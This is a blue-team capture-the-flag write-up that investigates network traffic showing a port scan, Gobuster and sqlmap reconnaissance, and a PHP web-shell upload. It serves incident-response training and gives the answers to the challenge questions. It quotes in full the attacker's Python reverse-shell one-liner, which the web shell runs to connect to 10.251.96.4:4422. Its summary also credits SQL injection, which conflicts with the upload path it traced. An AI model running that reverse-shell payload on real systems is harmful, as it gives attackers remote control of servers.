# Investigation  
# Network Analysis - Web Shell  

A retired Blue Team Lab Online challenge at 
https://blueteamlabs.online/home/challenge/network-analysis-web-shell-d4d3a2821b

### Scenario  
*The SOC received an alert in their SIEM for ‘Local to Local Port Scanning’ where 
an internal private IP began scanning another internal system. Can you investigate 
and determine if this activity is malicious or not?* 

## Question and Answer    

In a typical TCP three-way handshake a host will begin communication by sending a segment with the SYN (synchronization) flag set. If the server is listening on that port the server will respond with a segment with the SYN and ACK (acknowledgment) flags set. The client responds back with a segment with only the ACK flag set. 

host to server: SYN  
Server to host: SYN and ACK  
host to server: ACK  

A TCP SYN scan is a reconnaissance method to scan for open ports, which is based on the three-way handshake. The difference is, the host never responds with a segment with ACK flag set. Instead the host continues with a new segment to another port to be scanned with the SYN flag enabled. 

![TCP SYN scan](images/network-analysis-webshell-1.png)

The PCAP shows the pattern of TCP connect port scan occurred. The three-way handshake starts with a SYN from the client. In this PCAP the SYN communication comes from the source IP 10.251.96.4 to the destination IP 10.251.96.5.
The Time column also shows time in epoch time. The time change between each packet is short enough that it was likely done by an automated port scan tool. 

__Question__  
What is the IP responsible for conducting the port scan activity?  
__Answer__  
10.251.96.4  

This section will look into which ports were scanned in the TCP SYN scan. To do this open Wireshark Statistics menu, IPv4 Statistics, and Destinations and Ports.
Under the IP 10.251.96.4 choose TCP. The ports that were active in this PCAP are listed. The highest and lowest can be seen in the 1’s. Ports 1 to 1024 were scanned.  

![destinations and ports](images/network-analysis-webshell-2.png)  

__Question__  
What is the port range scanned by the suspicious host?  
__Answer__  
1-1024  

In Wireshark, notice the pattern of TCP frames that alternate between SYN from the address 10.251.96.4 and a response from the server. The three-way handshake that is usually completed does not complete. This type is known as a TCP SYN scan.

__Question__  
What is the type of port scan conducted?  
__Answer__  
TCP SYN Scan  

The next step is to search for the tools used by the host during its reconnaissance.
Set a Wireshark filter to view the HTTP requests going to the source device.
```  
ip.dst == 10.251.96.5 && http.request  
```  
Scrolling past the TCP SYN scan timeframe, this filter shows a list of GET calls to directories on the server. This pattern of GET calls to directories one by one in an alphabetical fashion and within a fast paced time frame is suspect of a script or tool.    

![TCP SYN](images/network-analysis-webshell-6.png)

Select a frame then scroll to HTTP and view the User-agent. Here it says Gobuster 3.0.1.  
Gobuster is a tool for penetration attacks that brute forces web server directories. 

Looking beyond the time frame of gobuster activity, another pattern emerges. A repeated HTTP POST request of Content-Type: application/x-www-form-urlencoded appears. This content type means the POST contains a key value pair.

![x-www-form-urlencoded](images/network-analysis-webshell-7.png)

Click on one of those POSTs in the view, scroll to HTTP and view the User-Agent. It says sqlmap. SQLmap is a penetration testing tool that finds sql injection vulnerabilities.  

__Question__  
Two more tools were used to perform reconnaissance against open ports, what were they?  
__Answer__  
gobuster 3.0.1, sqlmap 1.4.7  

Now look for what file was the entry point for the upload file. In Wireshark filter for POST method that would allow a user to content.
```   
http.request.method==POST   
```   
Scroll to the bottom past the sqlmap traffic from before.  

![sqlmap](images/network-analysis-webshell-8.png)

Click the last frame to show the HTTP Referer. Referer will tell where the user traffic was coming from when they accessed the shown web resource. This means the traffic came from the editprofile.php file on 10.251.96.5 on the victim device.  

__Question__  
What is the name of the php file through which the attacker uploaded a web shell?  
__Answer__  
editprofile.php    

Right click the frame 16102 that shows the HTTP referrer. Click Follow, TCP Stream.  
View the following: Content-Disposition: form-data; name="fileToUpload"; filename="dbfunctions.php"
The php file where these commands were attached to was dbfunctions.php.  

__Question__   
What is the name of the web shell that the attacker uploaded?  
__Answer__  
dbfunctions.php  

__Question__  
What is the parameter used in the web shell for executing commands?  
__Answer__
The query parameter attached to the GET request was cmd.

A HTTP request can include a query following the GET request using the question mark character followed by the query.
To specifically search for a cmd use the following Wireshark filter.
```
frame contains "?cmd="   
```   

![uploads](images/network-analysis-webshell-3.png)   

__Question__  
What is the first command executed by the attacker?  
Part of the HTTP GET query parameter was ?cmd=id  
The first command was, id. Likely the attacker ran this command to gather current user information. This might help them know if they had the correct privileges to run commands.  
__Answer__   
id

__Question__  
What is the type of shell connection the attacker obtains through command execution?  
Reverse because the command origin is from the targeted computer back to the attacker’s computer. It requires the server to run the command that opens the connection.  
__Answer__  
Reverse

__Question__  
What is the port he uses for the shell connection?
Via the last screenshot in the ?cmd= commands.  
Double click frame 16201 which is the last frame that has a subprocess call. In this window examine for the subprocess call.  
On the HTTP GET call, right click and copy, value.  

```
GET /uploads/dbfunctions.php?cmd=python%20-c%20%27import%20socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((%2210.251.96.4%22,4422));os.dup2(s.fileno(),0);%20os.dup2(s.fileno(),1);%20os.dup2(s.fileno(),2);p=subprocess.call([%22/bin/sh%22,%22-i%22]);%27 HTTP/1.1
```  

Paste into CyberChef and use URL decode to make the result more readable.    

```
GET /uploads/dbfunctions.php?cmd=python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.251.96.4",4422));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);' HTTP/1.1
```  

Here a python script is included as a command payload. The python script ran on the server and the purpose was to make a socket connection from the targeted server back to the attacker’s computer using port 4422.

![4422](images/network-analysis-webshell-4.png)   

__Answer__  
4422  

### Findings  
1. Traffic pattern from TCP port scan discovered.  
2. Traffic pattern from Gobuster discovered.  
3. Traffic pattern from SQLmap discovered.  
4. HTTP query with command to which opened a connection from victim to host.  

### Investigation Summary   
On February 7th 2021 at 16:31 UTC a host on the network began a TCP SYN scan against a server. Following the TCP SYN scan, the host ran a directory brute force attack using Gobuster, to reveal the directories on the server. Within the discovered directories the host was able to locate a directory with upload functionality. Using SQLMap the host identified an SQL injection vulnerability that this PHP file was vulnerable to. Then the host utilized this vulnerability to run a command on the server. This server side command was a python script that opened a socket connection from the server to the host on port 4422.  
We cannot say with certainty if the breach is still ongoing.  

### Who, What, Where, When, Why, How  
__Who__ 
A local host with IP 10.251.96.4   

__What__ 
Internal port scan, upload, and socket connection  

__Where__
A local host with IP 10.251.96.5   

__When__  
Feb 7, 2021 from 16:31:22 until 16:46:31 UTC  

__Why__ 
Run a python script that opens a remote connection to the server.   

__How__
Using TCP Port Scan method, Gobuster, and SQLmap.  

### Recommendations  
1. Isolate the host which had led the breach from the network.
2. Determine the user who ran the breach. Determine if their account should be suspended. 
3. Close the socket created from the server to the host.
4. Review additional network captures to determine if other servers on the network were targeted.
